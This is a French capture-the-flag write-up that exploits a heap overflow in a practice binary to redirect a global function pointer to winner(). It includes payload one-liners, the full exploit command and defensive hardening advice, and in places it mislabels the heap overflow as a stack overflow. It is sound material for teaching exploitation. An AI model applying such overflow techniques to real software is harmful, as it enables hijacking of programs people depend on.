# ex11 — Heap Overflow to Overwrite a Global Function Pointer (Winner Hijack)

## Objectif
Afficher la ligne indiquant que le niveau est terminé :
```
and we have a winner
```
en exploitant un **débordement de pile** pour écraser un **pointeur de fonction global** afin que le programme appelle `winner()` au lieu de la fonction par défaut.

---

## Reconnaissance

### Symboles
```bash
objdump -t ./bin | grep -E 'winner'
```
La sortie affiche :
```
08048494 g     F .text 00000025 winner
```
Ainsi, `winner()` se trouve à **0x08048494** et affiche la ligne de réussite.

### Désassemblage (GDB)
```bash
gdb -q ./bin
(gdb) break main
(gdb) run AAAA BBBB
(gdb) disassemble main
```
Comportement clé (résumé) :
- Allouer deux petits **objets** heap ; chacun ressemble à :
```c
  struct item { int tag; char *buf; };
  ```
- `strcpy(item1->buf, argv[1]);`   // **aucune vérification des limites**
- `strcpy(item2->buf, argv[2]);`   // **aucune vérification des limites**
- Plus tard, le programme affiche une ligne via un **pointeur de fonction indirect** dans `.data` (par défaut, une routine « non gagnante »).

### Explication
Comme `strcpy` dans `item1->buf` n'est pas limité, nous pouvons **déborder au-delà du tampon de pile de 8 octets** et écraser les **métadonnées/structures adjacentes de la pile**, en particulier le **pointeur `buf` dans le deuxième objet**.  
Si nous faisons pointer `item2->buf` vers le **pointeur de fonction global** dans `.data`, le deuxième `strcpy` **écrasera ce pointeur** avec l'adresse de `winner()`. Lorsque le programme l'appelle plus tard, nous gagnons.

---

## Exploit

### Étape 1 — Pointer `item2->buf` vers le pointeur de fonction global
Nous débordons `item1->buf` avec un remplissage, puis l'**adresse du fp global** (dans `.data`). Dans ce binaire, l'adresse cible était **`0x08049774`** (à partir du runtime/inspection). Le décalage fonctionnel pour atteindre `item2->buf` était de **20 octets**.

```bash
# argv[1] – débordement de item1->buf pour remplacer le pointeur item2->buf
python -c "print 'A'*20 + '\x74\x97\x04\x08'"
```

### Étape 2 — Remplacer ce pointeur de fonction par `winner()`
Envoyez l'adresse de `winner` (`0x08048494`) comme deuxième argument ; elle sera copiée par `strcpy` **à l'emplacement que nous venons de rediriger**.

```bash
# argv[2] – octets de winner()
python -c "print '\x94\x84\x04\x08'"
```

### Exécution en une seule ligne
```bash
./bin $(python -c "print 'A'*20 + '\x74\x97\x04\x08'") $(python -c "print '\x94\x84\x04\x08'")
```
**Résultat :**
```
and we have a winner @ 1755121491
```

> Remarques :
> - `\x74\x97\x04\x08` est le format **little‑endian** de `0x08049774` (adresse vers laquelle vous voulez que `item2->buf` pointe).
> - `\x94\x84\x04\x08'` est **little‑endian** pour `0x08048494` (`winner()`).
> - Les décalages peuvent varier en fonction de la disposition de l'allocateur, mais dans ce binaire, **20 octets** ont atteint de manière fiable `item2->buf`.

---

## Pourquoi cela fonctionne
- Deux objets heap sont alloués consécutivement.
- `strcpy` dans `item1->buf` (8 octets) **débordent** dans les champs de l'objet suivant.
- Nous écrasons **`item2->buf`** pour pointer vers un **pointeur de fonction global** dans `.data`.
- Le `strcpy` suivant copie notre deuxième argv **dans ce pointeur .data**, le remplaçant par `winner()`.
- Lorsque le programme appelle ensuite le pointeur, il passe à `winner()` et affiche la ligne de réussite.

---

## Défenses
- Remplacer `strcpy` par une **copie limitée** (`strncpy`/`memcpy` avec des vérifications de longueur explicites) et **valider les longueurs argv**.
- Séparer les **données de contrôle** (comme les pointeurs de fonction) des tampons contrôlés par l'utilisateur ; éviter de les placer à côté dans les mêmes objets de tas ou dans des objets de tas contigus.
- Compiler avec renforcement :
```bash
gcc -D_FORTIFY_SOURCE=2 -O2 -fstack-protector-strong -fPIE -pie       -Wl,-z,relro,-z,now -o bin fixed.c
```

---

## Récapitulatif des commandes
```bash
objdump -t ./bin | grep -i '\bwin\b'
gdb -q ./bin -ex 'b main' -ex 'run AAAA BBBB' -ex 'disas main' -ex quit

# Final exploit
./bin $(python -c "print 'A'*20 + '\x74\x97\x04\x08'")       $(python -c "print '\x94\x84\x04\x08'")
```

**Statut :** ✅ Réussite — `winner()` détourné ; « and we have a winner » affiché.
